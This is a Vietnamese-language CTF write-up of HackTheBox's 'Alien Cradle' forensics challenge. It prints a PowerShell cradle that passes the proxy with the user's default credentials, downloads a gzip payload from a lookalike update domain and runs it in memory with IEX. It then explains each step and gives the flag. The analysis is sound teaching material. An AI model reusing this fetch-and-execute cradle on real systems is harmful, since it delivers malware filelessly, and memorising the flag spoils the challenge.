---
title: "Alien Cradle"
description: "In an attempt for the aliens to find more information about the relic, they launched an attack targeting Pandora's close friends and partners that may know any secret information about it..."
pubDate: 2026-03-23
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Very Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "VeryEasy"
cover: "/images/covers/htb.jpg"
---

## 1. Scenario
* **Given:** một file tên `cradle.ps1`
* **Description:** Trong nỗ lực tìm kiếm thêm thông tin về cổ vật, người ngoài hành tinh đã phát động một cuộc tấn công nhắm vào những người bạn thân và đối tác của Pandora, bất kỳ người nào có thể biết thông tin bí mật về nó. Trong một sự cố gần đây được cho là do họ thực hiện, Pandora đã phát hiện một đoạn mã PowerShell kỳ lạ trong event logs, hay còn gọi là PowerShell cradle. Những đoạn mã này thường được sử dụng để tải xuống và thực thi giai đoạn tiếp theo của cuộc tấn công. Tuy nhiên, nó dường như bị mã hóa khó hiểu, và Pandora không thể hiểu được. Bạn có thể giúp cô ấy giải mã nó không?
* **Hints:**   
    * Không có gợi ý

## 2. Investigation
### POWERSHELL CRADLE

Nhận được file `.ps1`, mình dùng `VSCode` để mở nó ra:

```powershell
if([System.Security.Principal.WindowsIdentity]::GetCurrent().Name -ne 'secret_HQ\Arth'){exit};$w = New-Object net.webclient;$w.Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;$d = $w.DownloadString('http://windowsliveupdater.com/updates/33' + '96f3bf5a605cc4' + '1bd0d6e229148' + '2a5/2_34122.gzip.b64');$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String($d));$f = 'H' + 'T' + 'B' + '{p0w3rs' + 'h3ll' + '_Cr4d' + 'l3s_c4n_g3t' + '_th' + '3_j0b_d' + '0n3}';IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();
```

Format lại cho dễ nhìn hơn:
```powershell
if([System.Security.Principal.WindowsIdentity]::GetCurrent().Name -ne 'secret_HQ\Arth'){exit};
$w = New-Object net.webclient;
$w.Proxy.Credentials=[Net.CredentialCache]::DefaultNetworkCredentials;
$d = $w.DownloadString('http://windowsliveupdater.com/updates/33' + '96f3bf5a605cc4' + '1bd0d6e229148' + '2a5/2_34122.gzip.b64');
$s = New-Object IO.MemoryStream(,[Convert]::FromBase64String($d));$f = 'H' + 'T' + 'B' + '{p0w3rs' + 'h3ll' + '_Cr4d' + 'l3s_c4n_g3t' + '_th' + '3_j0b_d' + '0n3}';
IEX (New-Object IO.StreamReader(New-Object IO.Compression.GzipStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd();
```

Đầu tiên, chương trình kiểm tra xem user hiện tại có phải `secret_HQ\Arth` hay không. Nếu không khớp, script sẽ tự thoát.

Vậy nếu đúng user thì sao? Chương trình tạo một đối tượng `Net.WebClient`, rồi dùng thông tin xác thực của user để vượt qua `proxy` nhằm tránh bị firewall chặn file độc hại. Tiếp theo, nó tải về một file gzip dạng chuỗi base64 từ URL trên. Thay vì lưu file xuống ổ cứng, nó nạp thẳng dữ liệu vào bộ nhớ RAM - kỹ thuật này gọi là `FileLess`.

Tiếp đó, chương trình dùng `Invoke-Expression`, tức `IEX` (nhớ ngay câu hỏi trong buổi phỏng vấn ttv BKSec lol) để thực thi đoạn code gzip sau khi giải nén.


Btw, flag được hardcode ngay trong lệnh `$f = 'H' + 'T' + 'B' + '{p0w3rs' + 'h3ll' + '_Cr4d' + 'l3s_c4n_g3t' + '_th' + '3_j0b_d' + '0n3}';`

## 3. Solution
1. **Kết quả:** Flag là `HTB{p0w3rsh3ll_Cr4dl3s_c4n_g3t_th3_j0b_d0n3}`


